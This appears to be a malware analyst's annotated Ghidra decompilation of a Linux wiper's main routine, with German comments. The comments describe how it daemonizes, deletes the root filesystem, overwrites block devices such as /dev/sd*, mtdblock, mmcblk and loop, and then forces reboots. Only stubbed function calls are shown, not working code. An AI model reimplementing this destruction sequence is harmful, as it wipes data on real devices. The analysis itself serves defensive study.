/*
Die Funktion ist die Eigentlich Main Funktion
Sie starte mit einer Ausgabe von "Look out!"
Danach daemonized sie den Wiper. 


*/
undefined4
FUN_VerstecktenChildProzessKreierenUnabhaengigMachenInOUtErrRedirektAllesLöschenRebootSchliessen
          (void)

{
  int SyscallErfolgreich_;
  char *pcVar1;
  undefined4 in_a3;
  
  FUN_SycallWriteWrapper(); //Look out! ausgeben
  SyscallErfolgreich_ = FUN_SyscallForkWrapper(); //Fork Aufruf um einen neuen Child Prozess zu erstellen
  if (1 < SyscallErfolgreich_ + 1U) goto LAB_00401604;
  //SID setzt und sich selbst zum Session Leiter machen, zusammen mit Fork erstellt das einen von Terminals unabhängigen Hintergrundprozess
  FUN_SyscallSetSIDWrapper(); 
  SyscallErfolgreich_ = FUN_SyscallOpenWrapper(); //öffnet /dev/null
  if (SyscallErfolgreich_ < 0) goto LAB_00401614;
  FUN_Syscalldup2Wrapper(); //Weiterleitung von stdin zu /dev/null
  FUN_Syscalldup2Wrapper(); //Weiterleitung von stdout zu /dev/null
  FUN_Syscalldup2Wrapper(); //Weiterleitung von stderr zu /dev/null
  if (2 < SyscallErfolgreich_) {
    FUN_CloseSyscallWrapper(); //schließt /dev/null
  }
  SyscallErfolgreich_ = FUN_NeuenSpeicherMitAbsteigendenWertenInitialisieren(); //Kreiert absteigende Werte auf dem Heap die zum Überschreiben verwendet werden
  do {
    if (SyscallErfolgreich_ < 0) {
      return 0xffffffff;
    }
    SyscallErfolgreich_ = FUN_SyscallGetUIDWrapper(); // Überprüfen ob nicht root
    if (SyscallErfolgreich_ != 0) {
      FUN_EinträgeVonRootListenSpeichernLöschenWasNichtSpeziefischesDirectory(); 
    } // Löschen aller Einträge im Verzeichnis /
    FUN_DevSDXa_zUeberschreiben(); // /dev/sd* Überschreiben
    FUN_Mtdblock00_99Ueberschreiben(); // /dev/block/mtdblock* und /dev/mtdblock* überschreiben
    FUN_UeberschreibenVonDevBlockMMCblk00_99(); // /dev/block/mmcblock* und /dev/mmcblock* überschreiben
    FUN_IterierenDurchDevMTDUndAlleUeberschreiben(); // /dev/mtd* überschreiben
    FUN_DevLoopUeberschreiben(); // /dev/loop* überschreiben
    SyscallErfolgreich_ = FUN_SyscallGetUIDWrapper(); //User ID erhalten und überprüfen ob root
    if (SyscallErfolgreich_ == 0) {
      FUN_EinträgeVonRootListenSpeichernLöschenWasNichtSpeziefischesDirectory();
    } // Löschen aller Einträge des Verzeichnis /
    FUN_SyscallRebootWrapper(); // Mit Magic Byte 0x1234567: LINUX_REBOOT_CMD_RESTART
    FUN_SyscallRebootWrapper(); // Mit Magic Byte 0xa1b2c3d4: LINUX_REBOOT_CMD_RESTART2
    FUN_SyscallRebootWrapper(); // Mit Magic Byte 0x1234567: LINUX_REBOOT_CMD_RESTART
    FUN_SyscallRebootWrapper(); // Mit Magic Byte 0x4321fedc: LINUX_REBOOT_CMD_POWER_OFF
    SyscallErfolgreich_ = FUN_SyscallForkWrapper(); //Fork und in jedem neuen Child Prozesse reboot über execve an unterschiedlichen Stellen ausführen
    if (SyscallErfolgreich_ == 0) { //falls nach dem Fork im Child Process
LAB_00401710:
      FUN_InterneParameterAnpassenUndRebootMitExecveAufrufen("/sbin/reboot",0x4046a0,0,in_a3); //execve von /sbin/reboot
    } 
    else {
      SyscallErfolgreich_ = FUN_SyscallForkWrapper(); //Erneutes Fork im Parent Process
      if (SyscallErfolgreich_ == 0) {
        pcVar1 = "/bin/reboot"; //Child Process /bin/reboot als Variable sehen, später mit Execve aufgerufen
      }
      else {
        SyscallErfolgreich_ = FUN_SyscallForkWrapper(); // Fork im Parent Process
        if (SyscallErfolgreich_ == 0) {
          FUN_InterneParameterAnpassenUndRebootMitExecveAufrufen
                    ("/usr/sbin/reboot",0x40469c,0,in_a3); //Im Child Process /usr/sbin/reboot ausführen mit execve
          FUN_ExitProcessSyscallWiederholeSolangeKeinFehlerWennFehlerSyscallReturnSpeichernUndWiederholen
                    (); // Nach Reboot Aufruf Exit Syscall aufrufen in unendlichem Loop
          goto LAB_00401710; // falls nach Loop springen zu Anfang des execve reboot loops
        }
        SyscallErfolgreich_ = FUN_SyscallForkWrapper(); //Parent Proecess neuer Fork
        if (SyscallErfolgreich_ != 0) {
          FUN_ZeigerValidierenSpeicherDateLesenOrganisierenReservierenVerknüpfenUndEntfernenDifferenzBerechnenCleanupReturn
                    (DAT_00444b30); //Im Parent Prozess Speicher cleanup
          return 0;
        }
        pcVar1 = "/usr/bin/reboot"; //In Child Variable auf /usr/bin/reboot setzten
      }
      FUN_InterneParameterAnpassenUndRebootMitExecveAufrufen(pcVar1,(int)pcVar1,0,in_a3); //Gesetze Variable mit Execve ausführen
    }
LAB_00401604:
    //Loop für exit Syscall
    FUN_ExitProcessSyscallWiederholeSolangeKeinFehlerWennFehlerSyscallReturnSpeichernUndWiederholen(); 
LAB_00401614:
    FUN_CloseSyscallWrapper(); //Handle zu stdin schließen
    FUN_CloseSyscallWrapper(); //Handle zu stdou schließen
    FUN_CloseSyscallWrapper(); //Handle zu stderr schließen
    SyscallErfolgreich_ = FUN_NeuenSpeicherMitAbsteigendenWertenInitialisieren(); //Free von großem Speicherbereich
  } while( true );
}

